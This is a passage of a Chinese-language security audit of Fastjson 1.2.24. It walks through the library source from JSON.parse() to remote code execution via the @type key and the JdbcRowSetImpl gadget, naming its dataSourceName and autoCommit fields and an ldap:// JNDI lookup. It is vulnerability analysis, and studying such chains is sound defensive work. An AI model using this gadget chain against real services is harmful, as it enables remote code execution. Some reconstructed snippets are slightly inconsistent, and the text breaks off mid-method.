# Fastjson 1.2.24 完整代码审计：从 `JSON.parse()` 到 RCE 的底层逐行追踪

---

## 一、总览：整个调用链的 7 个阶段

```
JSON.parse(jsonString)
  → DefaultJSONParser 构造  (词法分析器就位)
    → DefaultJSONParser.parse()  (语法驱动)
      → parseObject(JSONObject, null)  (进入对象解析)
        → 检测到 "@type" 键
          → TypeUtils.loadClass(typeName)  【漏洞核心：加载任意类】
            → ParserConfig.getDeserializer(clazz)  【获取反序列化器】
              → JavaBeanDeserializer.deserialze()  【实例化 + 填充字段】
                → FieldDeserializer.setValue()  【反射调用 setter】
                  → setAutoCommit(true)
                    → JdbcRowSetImpl.connect()
                      → InitialContext.lookup("ldap://...")
                        → RCE
```

下面逐个阶段深入源码。

---

## 二、阶段 1：入口 — `JSON.java`

**文件**：`com/alibaba/fastjson/JSON.java` (行 127-129)

```java
public static Object parse(String text) {
    return parse(text, DEFAULT_PARSER_FEATURE);  // 转发到重载版本
}
```

`parse(String text)` 是最常用的反序列化入口。它直接转发到：

```java
// 行 131-144
public static Object parse(String text, int features) {
    if (text == null) {
        return null;
    }

    // 步骤①：创建 DefaultJSONParser，传入：
    //   - text：原始 JSON 字符串
    //   - ParserConfig.getGlobalInstance()：全局配置（包含 deserializer 注册表）
    //   - features：解析特性标志位
    DefaultJSONParser parser = new DefaultJSONParser(text,
        ParserConfig.getGlobalInstance(), features);

    // 步骤②：执行解析
    Object value = parser.parse();

    // 步骤③：处理 $ref 引用（循环引用处理）
    parser.handleResovleTask(value);

    // 步骤④：关闭词法分析器
    parser.close();

    return value;
}
```

**关键常量**（行 85）：
```java
public static String DEFAULT_TYPE_KEY = "@type";  // 这就是 @type 键的来源
```

**安全路径 vs 危险路径**：

`JSON.parseObject(String, Class)` 的安全路径（行 242-243）：
```java
public static <T> T parseObject(String json, Class<T> clazz, Feature... features) {
    return (T) parseObject(json, (Type) clazz, ParserConfig.global, null,
                           DEFAULT_PARSER_FEATURE, features);
}
```
传入指定 `Class<T>` 时，最终会走到 `DefaultJSONParser.parseObject(Type type)` (行 615)，**不会**走 `parseObject(Map, fieldName)` 的 `@type` 检测分支。这就是为什么 `JSON.parseObject(json, User.class)` 是安全的——它跳过了 `@type` 的判断逻辑。

`JSON.parse(String)` 的危险路径（行 127-129）：
```java
public static Object parse(String text) {
    return parse(text, DEFAULT_PARSER_FEATURE);
}
```
不指定目标类型，JSON 中的 `@type` 字段会被识别并用于加载任意类。

---

## 三、阶段 2：词法/语法分析器初始化 — `DefaultJSONParser` 构造

**文件**：`com/alibaba/fastjson/parser/DefaultJSONParser.java` (行 159-191)

```java
public DefaultJSONParser(final String input, final ParserConfig config, int features){
    // 创建 JSONScanner（词法分析器），将 JSON 字符串传入
    this(input, new JSONScanner(input, features), config);
}

public DefaultJSONParser(final Object input, final JSONLexer lexer, final ParserConfig config){
    this.lexer = lexer;       // 词法分析器：将字符串转为 token 流
    this.input = input;       // 原始输入
    this.config = config;     // 解析配置（反序列化器注册表、denyList）
    this.symbolTable = config.symbolTable;  // 符号表（字符串驻留，加速比较）

    // 预读第一个字符，初始化 token
    int ch = lexer.getCurrent();
    if (ch == '{') {
        lexer.next();
        ((JSONLexerBase) lexer).token = JSONToken.LBRACE;  // token = "{"
    } else if (ch == '[') {
        lexer.next();
        ((JSONLexerBase) lexer).token = JSONToken.LBRACKET; // token = "["
    } else {
        lexer.nextToken();  // 其他情况：走完整的词法分析
    }
}
```

当 JSON 以 `{` 开头时，token 被初始化为 `LBRACE`（值为 12），表示一个 JSON 对象的开始。

**关键设计——symbolTable**：`symbolTable` 是一个字符串驻留池。JSON 中解析出的字符串会先查 symbolTable，如果已有相同内容的字符串则返回同一个引用。这使得后续的 `key == JSON.DEFAULT_TYPE_KEY` 可以用 `==`（引用比较）而非 `.equals()` 来判断，提高性能。

---

## 四、阶段 3：语法分析入口 — `DefaultJSONParser.parse()`

**文件**：`com/alibaba/fastjson/parser/DefaultJSONParser.java` (行 1292-1388)

```java
public Object parse() {
    return parse(null);  // fieldName 为 null
}

public Object parse(Object fieldName) {
    final JSONLexer lexer = this.lexer;
    switch (lexer.token()) {
        // ... 其他 case ...
        case LBRACE:   // ← JSON 以 { 开头，走这个分支
            JSONObject object = new JSONObject(lexer.isEnabled(Feature.OrderedField));
            return parseObject(object, fieldName);  // 调用核心解析方法
        case LBRACKET:
            JSONArray array = new JSONArray();
            parseArray(array, fieldName);
            return array;
        case LITERAL_INT:
            Number intValue = lexer.integerValue();
            lexer.nextToken();
            return intValue;
        case LITERAL_FLOAT:
            Object value = lexer.decimalValue(lexer.isEnabled(Feature.UseBigDecimal));
            lexer.nextToken();
            return value;
        case LITERAL_STRING:
            String stringLiteral = lexer.stringVal();
            lexer.nextToken(JSONToken.COMMA);
            return stringLiteral;
        case NULL:
            lexer.nextToken();
            return null;
        case TRUE:
            lexer.nextToken();
            return Boolean.TRUE;
        case FALSE:
            lexer.nextToken();
            return Boolean.FALSE;
        // ... 其他 case ...
    }
}
```

token 是 `LBRACE`（`{`），所以创建一个空的 `JSONObject`，然后调用 `parseObject(Map object, Object fieldName)`。

---

## 五、阶段 4：核心解析 `parseObject(Map, fieldName)` — `@type` 检测

**这是整个漏洞最关键的方法。** 文件：`DefaultJSONParser.java` (行 205-594)

### 5.1 方法签名和主循环结构

```java
public final Object parseObject(final Map object, Object fieldName) {
    final JSONLexer lexer = this.lexer;

    // 处理 null
    if (lexer.token() == JSONToken.NULL) {
        lexer.nextToken();
        return null;
    }

    // 处理空对象 {}
    if (lexer.token() == JSONToken.RBRACE) {
        lexer.nextToken();
        return object;
    }

    // 确认当前 token 是 { 或 ,
    if (lexer.token() != JSONToken.LBRACE && lexer.token() != JSONToken.COMMA) {
        throw new JSONException("syntax error, expect {, actual "
            + lexer.tokenName() + ", " + lexer.info());
    }

    // ===== 主循环：逐对读取 key:value =====
    ParseContext context = this.context;
    try {
        boolean setContextFlag = false;
        for (;;) {
            // ----- 步骤 1：跳过空白 -----
            lexer.skipWhitespace();
            char ch = lexer.getCurrent();

            // 处理多余的逗号（AllowArbitraryCommas 特性）
            if (lexer.isEnabled(Feature.AllowArbitraryCommas)) {
                while (ch == ',') {
                    lexer.next();
                    lexer.skipWhitespace();
                    ch = lexer.getCurrent();
                }
            }

            // ----- 步骤 2：解析 key -----
            boolean isObjectKey = false;
            Object key;
            if (ch == '"') {
                // 双引号开头 → 标准 JSON 字符串 key
                key = lexer.scanSymbol(symbolTable, '"');
                lexer.skipWhitespace();
                ch = lexer.getCurrent();
                if (ch != ':') {
                    throw new JSONException("expect ':' at " + lexer.pos()
                        + ", name " + key);
                }
            } else if (ch == '}') {
                // 遇到 }，对象结束
                lexer.next();
                lexer.resetStringPosition();
                lexer.nextToken();
                // ... 上下文处理 ...
                return object;
            } else if (ch == '\'') {
                // 单引号 key（AllowSingleQuotes）
                if (!lexer.isEnabled(Feature.AllowSingleQuotes)) {
                    throw new JSONException("syntax error");
                }
                key = lexer.scanSymbol(symbolTable, '\'');
                lexer.skipWhitespace();
                ch = lexer.getCurrent();
                if (ch != ':') {
                    throw new JSONException("expect ':' at " + lexer.pos());
                }
            } else if (ch == EOI) {
                throw new JSONException("syntax error");
            } else if (ch == ',') {
                throw new JSONException("syntax error");
            } else if ((ch >= '0' && ch <= '9') || ch == '-') {
                // 数字 key
                lexer.resetStringPosition();
                lexer.scanNumber();
                if (lexer.token() == JSONToken.LITERAL_INT) {
                    key = lexer.integerValue();
                } else {
                    key = lexer.decimalValue(true);
                }
                ch = lexer.getCurrent();
                if (ch != ':') {
                    throw new JSONException("parse number key error" + lexer.info());
                }
            } else if (ch == '{' || ch == '[') {
                // key 本身是对象或数组
                lexer.nextToken();
                key = parse();
                isObjectKey = true;
            } else {
                // 无引号 key（AllowUnQuotedFieldNames）
                if (!lexer.isEnabled(Feature.AllowUnQuotedFieldNames)) {
                    throw new JSONException("syntax error");
                }
                key = lexer.scanSymbolUnQuoted(symbolTable);
                lexer.skipWhitespace();
                ch = lexer.getCurrent();
                if (ch != ':') {
                    throw new JSONException("expect ':' at " + lexer.pos()
                        + ", actual " + ch);
                }
            }

            // ----- 步骤 3：跳过 ':' -----
            if (!isObjectKey) {
                lexer.next();          // 消费 ':'
                lexer.skipWhitespace(); // 跳过空白
            }

            ch = lexer.getCurrent();
            lexer.resetStringPosition();

            // ╔══════════════════════════════════════════════════════════╗
            // ║  ★★★ 漏洞核心分支：@type 检测 ★★★                        ║
            // ╚══════════════════════════════════════════════════════════╝
```

### 5.2 漏洞核心：`@type` 分支（行 320-369）

```java
            if (key == JSON.DEFAULT_TYPE_KEY    // key 是 "@type"
                && !lexer.isEnabled(Feature.DisableSpecialKeyDetect)) {

                // ① 读取 @type 的值（类名）
                //    例如 "com.sun.rowset.JdbcRowSetImpl"
                String typeName = lexer.scanSymbol(symbolTable, '"');

                // ② ★ 漏洞核心：通过类名加载任意类 ★
                Class<?> clazz = TypeUtils.loadClass(typeName,
                    config.getDefaultClassLoader());

                if (clazz == null) {
                    // 类加载失败 → 降级为普通字符串
                    object.put(JSON.DEFAULT_TYPE_KEY, typeName);
                    continue;
                }

                // ③ 推进 token
                lexer.nextToken(JSONToken.COMMA);

                // ④ 特殊情况：@type 后面直接是 }
                //    例如 {"@type":"java.util.HashMap"}
                if (lexer.token() == JSONToken.RBRACE) {
                    lexer.nextToken(JSONToken.COMMA);
                    try {
                        Object instance = null;
                        ObjectDeserializer deserializer =
                            this.config.getDeserializer(clazz);
                        if (deserializer instanceof JavaBeanDeserializer) {
                            instance = ((JavaBeanDeserializer) deserializer)
                                .createInstance(this, clazz);
                        }
                        if (instance == null) {
                            if (clazz == Cloneable.class) {
                                instance = new HashMap();
                            } else if ("java.util.Collections$EmptyMap"
                                .equals(typeName)) {
                                instance = Collections.emptyMap();
                            } else {
                                instance = clazz.newInstance();
                            }
                        }
                        return instance;
                    } catch (Exception e) {
                        throw new JSONException("create instance error", e);
                    }
                }

                // ⑤ 设置解析状态
                this.setResolveStatus(TypeNameRedirect);

                // ⑥ 弹出当前上下文
                if (this.context != null && !(fieldName instanceof Integer)) {
                    this.popContext();
                }

                // ⑦ 如果 JSON 中已经解析了其他 key，尝试类型转换
                if (object.size() > 0) {
                    Object newObj = TypeUtils.cast(object, clazz, this.config);
                    this.parseObject(newObj);
                    return newObj;
                }

                // ⑧ ★ 获取反序列化器并执行反序列化 ★
                ObjectDeserializer deserializer = config.getDeserializer(clazz);
                return deserializer.deserialze(this, clazz, fieldName);
            }
```

**逐句解释**：

1. **`key == JSON.DEFAULT_TYPE_KEY`**：使用 `==` 比较引用（而非 `.equals()`）。由于 symbolTable 的驻留机制，JSON 中出现的 `"@type"` 字符串和常量 `DEFAULT_TYPE_KEY` 是**同一个对象引用**。这种设计使字符串比较从 O(n) 降为 O(1)，但也意味着只要 JSON 中出现 `@type` 就能触发特殊逻辑。

2. **`lexer.scanSymbol(symbolTable, '"')`**：从词法分析器中读取 `@type` 的值，即目标类名。例如 `"com.sun.rowset.JdbcRowSetImpl"`。

3. **`TypeUtils.loadClass(typeName, ...)`**：通过类名加载类。**此处没有任何白名单或黑名单检查**，只要能加载就返回 Class 对象。详见第六节。

4. **`config.getDeserializer(clazz)`**：从 ParserConfig 中获取该类的反序列化器。对于 `JdbcRowSetImpl` 这种普通 JavaBean，返回的是 `JavaBeanDeserializer`。详见第七节。

5. **`deserializer.deserialze(this, clazz, fieldName)`**：由反序列化器接手，解析 JSON 中剩余的字段（如 `dataSourceName`、`autoCommit`），并通过反射调用对应的 setter 方法。详见第八节。

### 5.3 正常 key 的处理（行 435-594）

对于非 `@type` 的普通 key，根据 value 的类型分别处理：

```java
                // ----- 字符串 value -----
                if (ch == '"') {
                    lexer.scanString();
                    String strValue = lexer.stringVal();
                    value = strValue;
                    object.put(key, value);
                }
                // ----- 数字 value -----
                else if (ch >= '0' && ch <= '9' || ch == '-') {
                    lexer.scanNumber();
                    if (lexer.token() == JSONToken.LITERAL_INT) {
                        value = lexer.integerValue();
                    } else {
                        value = lexer.decimalValue(
                            lexer.isEnabled(Feature.UseBigDecimal));
                    }
                    object.put(key, value);
                }
                // ----- 数组 value -----
                else if (ch == '[') {
                    lexer.nextToken();
                    JSONArray list = new JSONArray();
                    this.parseArray(list, key);
                    value = list;
                    object.put(key, value);
                }
                // ----- 嵌套对象 value -----
                else if (ch == '{') {
                    lexer.nextToken();
                    JSONObject input = new JSONObject(
                        lexer.isEnabled(Feature.OrderedField));
                    Object obj = this.parseObject(input, key);
                    object.put(key, obj);
                }
                // ----- 其他（true/false/null 等）-----
                else {
                    lexer.nextToken();
                    value = parse();
                    object.put(key, value);
                }
```

这些 value 被存入 `object`（即最初创建的 `JSONObject`），最终返回。

---

## 六、阶段 5：类加载 — `TypeUtils.loadClass()`

**文件**：`com/alibaba/fastjson/util/TypeUtils.java` (行 973-1048)

```java
public static Class<?> loadClass(String className) {
    return loadClass(className, null);
}

public static Class<?> loadClass(String className, ClassLoader classLoader) {
    if (className == null || className.length() == 0) {
        return null;
    }

    // ① 先从缓存 mappings 中查找
    Class<?> clazz = mappings.get(className);
    if (clazz != null) {
        return clazz;
    }

    // ② 数组类型特殊处理
    //    例如 "[Ljava.lang.String;" → String[]
    if (className.charAt(0) == '[') {
        Class<?> componentType = loadClass(className.substring(1), classLoader);
        return Array.newInstance(componentType, 0).getClass();
    }

    // ③ JVM 内部类型名处理
    //    例如 "Ljava/lang/String;" → java.lang.String
    if (className.startsWith("L") && className.endsWith(";")) {
        String newClassName = className.substring(1, className.length() - 1);
        return loadClass(newClassName, classLoader);
    }

    // ④ 尝试用指定的 classLoader 加载
    try {
        if (classLoader != null) {
            clazz = classLoader.loadClass(className);
            mappings.put(className, clazz);  // 加入缓存
            return clazz;
        }
    } catch (Throwable e) {
        e.printStackTrace();
        // skip — 加载失败不抛异常，继续尝试下一个 ClassLoader
    }

    // ⑤ 尝试用当前线程的 ContextClassLoader 加载
    try {
        ClassLoader contextClassLoader = Thread.currentThread()
            .getContextClassLoader();
        if (contextClassLoader != null) {
            clazz = contextClassLoader.loadClass(className);
            mappings.put(className, clazz);
            return clazz;
        }
    } catch (Throwable e) {
        // skip
    }

    // ⑥ 最后尝试 Class.forName（使用调用类的 ClassLoader）
    try {
        clazz = Class.forName(className);
        mappings.put(className, clazz);
        return clazz;
    } catch (Throwable e) {
        // skip
    }

    return clazz;  // 所有方式都失败时返回 null
}
```

**为什么没有安全检查？** 整个方法纯粹是"通过类名找类"的工具方法：
- 只做了缓存查询、数组类型/内部类型名的字符串处理
- 依次尝试三种 ClassLoader
- **没有任何白名单验证**
- **没有任何黑名单验证**

这意味着只要 JVM 的 classpath 中存在该类，就能被加载并返回。`com.sun.rowset.JdbcRowSetImpl` 是 JDK 自带的类（在 `rt.jar` 中），任何标准 JDK 环境都能加载。

---

## 七、阶段 6：获取反序列化器 — `ParserConfig.getDeserializer()`

**文件**：`com/alibaba/fastjson/parser/ParserConfig.java` (行 305-467)

### 7.1 入口方法

```java
public ObjectDeserializer getDeserializer(Type type) {
    // ① 先从 IdentityHashMap 缓存中查找
    //    IdentityHashMap 用 == 比较 key（引用比较），比 HashMap 的 equals 更快
    ObjectDeserializer derializer = this.derializers.get(type);
    if (derializer != null) {
        return derializer;
    }

    // ② 类型分发
    if (type instanceof Class<?>) {
        return getDeserializer((Class<?>) type, type);
    }

    if (type instanceof ParameterizedType) {
        Type rawType = ((ParameterizedType) type).getRawType();
        if (rawType instanceof Class<?>) {
            return getDeserializer((Class<?>) rawType, type);
        } else {
            return getDeserializer(rawType);
        }
    }

    return JavaObjectDeserializer.instance;  // 兜底
}
```

### 7.2 核心方法 — `getDeserializer(Class, Type)`

```java
public ObjectDeserializer getDeserializer(Class<?> clazz, Type type) {
    // ① 再次查询缓存
    ObjectDeserializer derializer = derializers.get(type);
    if (derializer != null) {
        return derializer;
    }

    if (type == null) {
        type = clazz;
    }

    derializer = derializers.get(type);
    if (derializer != null) {
        return derializer;
    }

    // ② 处理 @JSONType 注解的 mappingTo
    {
        JSONType annotation = clazz.getAnnotation(JSONType.class);
        if (annotation != null) {
            Class<?> mappingTo = annotation.mappingTo();
            if (mappingTo != Void.class) {
                return getDeserializer(mappingTo, mappingTo);
            }
        }
    }

    // ③ 泛型相关处理
    if (type instanceof WildcardType || type instanceof TypeVariable
        || type instanceof ParameterizedType) {
        derializer = derializers.get(clazz);
    }

    if (derializer != null) {
        return derializer;
    }

    // ④ ★ denyList 检查（1.2.24 唯一的"安全机制"）★
    String className = clazz.getName();
    className = className.replace('$', '.');
    for (int i = 0; i < denyList.length; ++i) {
        String deny = denyList[i];
        if (className.startsWith(deny)) {
            throw new JSONException("parser deny : " + className);
        }
    }
    // denyList 默认值（行 147）：
    //   private String[] denyList = new String[] { "java.lang.Thread" };
    //   只拦截 java.lang.Thread 及其子类！
    //   "com.sun.rowset.JdbcRowSetImpl" 不以 "java.lang.Thread" 开头 → 通过！

    // ⑤ 各种特殊类型判断
    if (className.startsWith("java.awt.") && AwtCodec.support(clazz)) {
        // AWT 相关类
        derializer = AwtCodec.instance;
    }

    if (!jdk8Error) {
        try {
            if (className.startsWith("java.time.")) {
                // Java 8 时间类注册
                derializers.put(Class.forName("java.time.LocalDateTime"),
                    Jdk8DateCodec.instance);
                // ... 其他 java.time.* 类 ...
                derializer = derializers.get(clazz);
            } else if (className.startsWith("java.util.Optional")) {
                // Optional 类注册
                derializers.put(Class.forName("java.util.Optional"),
                    OptionalCodec.instance);
                // ... 其他 Optional* 类 ...
                derializer = derializers.get(clazz);
            }
        } catch (Throwable e) {
            jdk8Error = true;
        }
    }

    // ⑥ 枚举、数组、集合、Map、Throwable 等特殊处理
    if (derializer == null) {
        derializer = derializers.get(type);
    }

    if (derializer != null) {
        return derializer;
    }

    if (clazz.isEnum()) {
        derializer = new EnumDeserializer(clazz);
    } else if (clazz.isArray()) {
        derializer = ObjectArrayCodec.instance;
    } else if (clazz == Set.class || clazz == HashSet.class
        || clazz == Collection.class || clazz == List.class
        || clazz == ArrayList.class) {
        derializer = CollectionCodec.instance;
    } else if (Collection.class.isAssignableFrom(clazz)) {
        derializer = CollectionCodec.instance;
    } else if (Map.class.isAssignableFrom(clazz)) {
        derializer = MapDeserializer.instance;
    } else if (Throwable.class.isAssignableFrom(clazz)) {
        derializer = new ThrowableDeserializer(this, clazz);
    } else {
        // ⑦ 兜底：创建 JavaBeanDeserializer
        derializer = createJavaBeanDeserializer(clazz, type);
    }

    // ⑧ 缓存并返回
    putDeserializer(type, derializer);
    return derializer;
}
```

### 7.3 denyList 分析

在 1.2.24 中，denyList 的初始化过程如下：

```java
// 行 147：实例字段初始值
private String[] denyList = new String[] { "java.lang.Thread" };

// 行 124：系统属性读取
public static final String[] DENYS = readSystemDenyPropety();
// readSystemDenyPropety() 读取 "fastjson.parser.deny" 系统属性

// 行 263-264：构造函数中
addDeny("java.lang.Thread");  // 再次确保 java.lang.Thread 在 denyList 中
addItemsToDeny(DENYS);        // 添加系统属性中的 deny 项
```

**结论**：默认 denyList 仅拦截 `java.lang.Thread`（及其前缀匹配的子类）。`com.sun.rowset.JdbcRowSetImpl` 完全不受限制。攻击面极大。

### 7.4 `createJavaBeanDeserializer` — 创建反序列化器（行 469-602）

```java
public ObjectDeserializer createJavaBeanDeserializer(Class<?> clazz, Type type) {
    boolean asmEnable = this.asmEnable;
    // asmEnable：是否启用 ASM 字节码生成
    //   默认 true（非 Android 环境）
    //   ASM 可以动态生成反序列化器类，性能比反射更好

    // ① 检查 @JSONType 注解
    if (asmEnable) {
        JSONType jsonType = clazz.getAnnotation(JSONType.class);
        if (jsonType != null) {
            // 处理自定义反序列化器
            Class<?> deserializerClass = jsonType.deserializer();
            if (deserializerClass != Void.class) {
                try {
                    Object deseralizer = deserializerClass.newInstance();
                    if (deseralizer instanceof ObjectDeserializer) {
                        return (ObjectDeserializer) deseralizer;
                    }
                } catch (Throwable e) { /* skip */ }
            }

            asmEnable = jsonType.asm();  // 注解可以关闭 ASM
        }

        // ② 检查类的访问级别（非 public 类不能用 ASM）
        if (asmEnable) {
            Class<?> superClass = JavaBeanInfo.getBuilderClass(jsonType);
            if (superClass == null) {
                superClass = clazz;
            }

            for (;;) {
                if (!Modifier.isPublic(superClass.getModifiers())) {
                    asmEnable = false;
                    break;
                }
                superClass = superClass.getSuperclass();
                if (superClass == Object.class || superClass == null) {
                    break;
                }
            }
        }
    }

    // ③ 更多 ASM 可行性检查
    // - 泛型参数数量 > 0 → 不使用 ASM
    // - 外部 ClassLoader 加载的类 → 不使用 ASM
    // - 接口 → 不使用 ASM
    // - 字段数 > 200 → 不使用 ASM
    // - 字段类型不公开 → 不使用 ASM
    // - 内部类且非静态 → 不使用 ASM

    // ④ 如果不满足 ASM 条件 → 使用 JavaBeanDeserializer
    if (!asmEnable) {
        return new JavaBeanDeserializer(this, clazz, type);
    }

    // ⑤ 使用 ASM 生成反序列化器
    JavaBeanInfo beanInfo = JavaBeanInfo.build(clazz, type, propertyNamingStrategy);
    try {
        return asmFactory.createJavaBeanDeserializer(this, beanInfo);
    } catch (NoSuchMethodException ex) {
        return new JavaBeanDeserializer(this, clazz, type);
    } catch (JSONException asmError) {
        return new JavaBeanDeserializer(this, beanInfo);
    } catch (Exception e) {
        throw new JSONException("create asm deserializer error, "
            + clazz.getName(), e);
    }
}
```

对于 `JdbcRowSetImpl`，由于它在 `rt.jar` 中且是 public 类，通常会走 ASM 生成路径。但无论走 ASM 还是 JavaBeanDeserializer，核心逻辑是一样的：**反射创建实例 + 调用 setter**。

---

## 八、阶段 7：JavaBean 反序列化 — `JavaBeanDeserializer.deserialze()`

**文件**：`com/alibaba/fastjson/parser/deserializer/JavaBeanDeserializer.java` (行 266-699)

这是最复杂的方法，负责逐字段解析 JSON 并调用对应的 setter。

### 8.1 方法入口

```java
protected <T> T deserialze(DefaultJSONParser parser,
                           Type type, Object fieldName,
                           Object object, int features) {
    final JSONLexerBase lexer = (JSONLexerBase) parser.lexer;

    // null 处理
    int token = lexer.token();
    if (token == JSONToken.NULL) {
        lexer.nextToken(JSONToken.COMMA);
        return null;
    }

    // 空对象 {} 处理
    if (token == JSONToken.RBRACE) {
        lexer.nextToken(JSONToken.COMMA);
        if (object == null) {
            object = createInstance(parser, type);
        }
        return (T) object;
    }

    // 确认当前是 { 或 ,
    if (token != JSONToken.LBRACE && token != JSONToken.COMMA) {
        // ... 错误处理 ...
    }

    // ===== 主循环：逐字段处理 =====
    for (int fieldIndex = 0;; fieldIndex++) {
        String key = null;
        FieldDeserializer fieldDeser = null;
        FieldInfo fieldInfo = null;
        Class<?> fieldClass = null;
        JSONField feildAnnotation = null;

        // ① 尝试快速匹配
        //    如果 fieldIndex 在 sortedFieldDeserializers 范围内
        //    假设字段顺序与 JSON 中的顺序一致
        if (fieldIndex < sortedFieldDeserializers.length) {
            fieldDeser = sortedFieldDeserializers[fieldIndex];
            fieldInfo = fieldDeser.fieldInfo;
            fieldClass = fieldInfo.fieldClass;
            feildAnnotation = fieldInfo.getAnnotation();
        }

        boolean matchField = false;
        boolean valueParsed = false;
        Object fieldValue = null;

        if (fieldDeser != null) {
            char[] name_chars = fieldInfo.name_chars;

            // 根据字段类型选择不同的扫描方法
            if (fieldClass == int.class || fieldClass == Integer.class) {
                fieldValue = lexer.scanFieldInt(name_chars);
                // scanFieldInt 内部：
                //   1. 扫描 JSON key，与 name_chars 逐字符比较
                //   2. 如果匹配，跳过 " : "，读取整数值
                //   3. 设置 lexer.matchStat：
                //      > 0  → 匹配成功
                //      = NOT_MATCH_NAME → 名字不匹配
                //      = NOT_MATCH → 类型不匹配
                if (lexer.matchStat > 0) {
                    matchField = true;
                    valueParsed = true;
                } else if (lexer.matchStat == JSONLexer.NOT_MATCH_NAME) {
                    continue;  // 名字不匹配，尝试下一个字段
                }
            } else if (fieldClass == long.class || fieldClass == Long.class) {
                fieldValue = lexer.scanFieldLong(name_chars);
                // ... 同上逻辑 ...
            } else if (fieldClass == String.class) {
                fieldValue = lexer.scanFieldString(name_chars);
                // ... 同上逻辑 ...
            } else if (fieldClass == boolean.class || fieldClass == Boolean.class) {
                fieldValue = lexer.scanFieldBoolean(name_chars);
                // ... 同上逻辑 ...
            } else if (fieldClass == float.class || fieldClass == Float.class) {
                fieldValue = lexer.scanFieldFloat(name_chars);
                // ... 同上逻辑 ...
            } else if (fieldClass == double.class || fieldClass == Double.class) {
                fieldValue = lexer.scanFieldDouble(name_chars);
                // ... 同上逻辑 ...
            } else if (fieldClass.isEnum() /* ... */) {
                fieldValue = this.scanEnum(lexer, name_chars, fieldValueDeserilizer);
                // ... 同上逻辑 ...
            } else if (fieldClass == int[].class) {
                fieldValue = lexer.scanFieldIntArray(name_chars);
                // ... 同上逻辑 ...
            } else if (fieldClass == float[].class) {
                fieldValue = lexer.scanFieldFloatArray(name_chars);
                // ... 同上逻辑 ...
            } else if (fieldClass == float[][].class) {
                fieldValue = lexer.scanFieldFloatArray2(name_chars);
                // ... 同上逻辑 ...
            } else if (lexer.matchField(name_chars)) {
                // 通用匹配：只匹配字段名，不读取值
                matchField = true;
            } else {
                continue;
            }
        }

        // ② 如果快速匹配失败，走通用解析路径
        if (!matchField) {
            key = lexer.scanSymbol(parser.symbolTable);

            if (key == null) {
                token = lexer.token();
                if (token == JSONToken.RBRACE) {
                    lexer.nextToken(JSONToken.COMMA);
                    break;  // 遇到 }，结束
                }
                // ... 错误处理 ...
            }

            // ★ $ref 引用处理
            if ("$ref" == key) {
                // ... 循环引用处理 ...
            }

            // ★ @type 处理（子类型重定向）
            if (JSON.DEFAULT_TYPE_KEY == key) {
                lexer.nextTokenWithColon(JSONToken.LITERAL_STRING);
                if (lexer.token() == JSONToken.LITERAL_STRING) {
                    String typeName = lexer.stringVal();
                    lexer.nextToken(JSONToken.COMMA);

                    if (typeName.equals(beanInfo.typeName)) {
                        // 类型名相同，继续
                        if (lexer.token() == JSONToken.RBRACE) {
                            lexer.nextToken();
                            break;
                        }
                        continue;
                    }

                    // 子类型：调用 TypeUtils.loadClass 加载
                    ParserConfig config = parser.getConfig();
                    ObjectDeserializer deserizer =
                        getSeeAlso(config, this.beanInfo, typeName);
                    Class<?> userType = null;
                    if (deserizer == null) {
                        userType = TypeUtils.loadClass(typeName,
                            config.getDefaultClassLoader());

                        Class<?> expectClass = TypeUtils.getClass(type);
                        if (expectClass == null ||
                            (userType != null
                             && expectClass.isAssignableFrom(userType))) {
                            deserizer = parser.getConfig()
                                .getDeserializer(userType);
                        } else {
                            throw new JSONException("type not match");
                        }
                    }

                    return (T) deserizer.deserialze(parser, userType, fieldName);
                }
            }
        }

        // ③ 创建实例（仅第一次）
        if (object == null && fieldValues == null) {
            object = createInstance(parser, type);
            if (object == null) {
                fieldValues = new HashMap<String, Object>(
                    this.fieldDeserializers.length);
            }
            childContext = parser.setContext(context, object, fieldName);
        }

        // ④ 设置字段值
        if (matchField) {
            if (!valueParsed) {
                fieldDeser.parseField(parser, object, type, fieldValues);
            } else {
                if (object == null) {
                    fieldValues.put(fieldInfo.name, fieldValue);
                } else if (fieldValue == null) {
                    // 原始类型不设置 null
                    if (fieldClass != int.class
                        && fieldClass != long.class
                        && fieldClass != float.class
                        && fieldClass != double.class
                        && fieldClass != boolean.class) {
                        fieldDeser.setValue(object, fieldValue);
                    }
                } else {
                    fieldDeser.setValue(object, fieldValue);
                }
                if (lexer.matchStat == JSONLexer.END) {
                    break;
                }
            }
        } else {
            // 非快速匹配路径
            boolean match = parseField(parser, key, object, type, fieldValues);
            if (!match) {
                if (lexer.token() == JSONToken.RBRACE) {
                    lexer.nextToken();
                    break;
                }
                continue;
            }
        }

        // ⑤ 处理下一个 token
        if (lexer.token() == JSONToken.COMMA) {
            continue;  // 逗号 → 继续循环
        }

        if (lexer.token() == JSONToken.RBRACE) {
            lexer.nextToken(JSONToken.COMMA);
            break;  // 右花括号 → 结束
        }
    }

    return (T) object;
}
```

### 8.2 `createInstance` — 反射创建对象（行 89-181）

```java
public Object createInstance(DefaultJSONParser parser, Type type) {
    // 接口类型：返回动态代理
    if (type instanceof Class) {
        if (clazz.isInterface()) {
            Class<?> clazz = (Class<?>) type;
            ClassLoader loader = Thread.currentThread()
                .getContextClassLoader();
            final JSONObject obj = new JSONObject();
            Object proxy = Proxy.newProxyInstance(loader,
                new Class<?>[] { clazz }, obj);
            return proxy;
        }
    }

    // 没有默认构造函数 → 返回 null
    if (beanInfo.defaultConstructor == null) {
        return null;
    }

    Object object;
    try {
        Constructor<?> constructor = beanInfo.defaultConstructor;
        if (beanInfo.defaultConstructorParameterSize == 0) {
            // 无参构造 → 直接 newInstance
            object = constructor.newInstance();
            // 对于 JdbcRowSetImpl：
            //   等价于 new JdbcRowSetImpl()
            //   此时 dataSourceName = null, autoCommit = false
        } else {
            // 有参构造（内部类等场景）→ 传入外部类实例
            ParseContext context = parser.getContext();
            String parentName = context.object.getClass().getName();
            // ... 内部类构造处理 ...
            object = constructor.newInstance(context.object);
        }
    } catch (Exception e) {
        throw new JSONException("create instance error, class "
            + clazz.getName(), e);
    }

    // InitStringFieldAsEmpty：将所有 String 字段初始化为 ""
    if (parser != null
        && parser.lexer.isEnabled(Feature.InitStringFieldAsEmpty)) {
        for (FieldInfo fieldInfo : beanInfo.fields) {
            if (fieldInfo.fieldClass == String.class) {
                try {
                    fieldInfo.set(object, "");
                } catch (Exception e) {
                    throw new JSONException("create instance error, class "
                        + clazz.getName(), e);
                }
            }
        }
    }

    return object;
}
```

### 8.3 字段解析 — `DefaultFieldDeserializer.parseField()`（行 43-86）

```java
@Override
public void parseField(DefaultJSONParser parser, Object object,
                       Type objectType, Map<String, Object> fieldValues) {
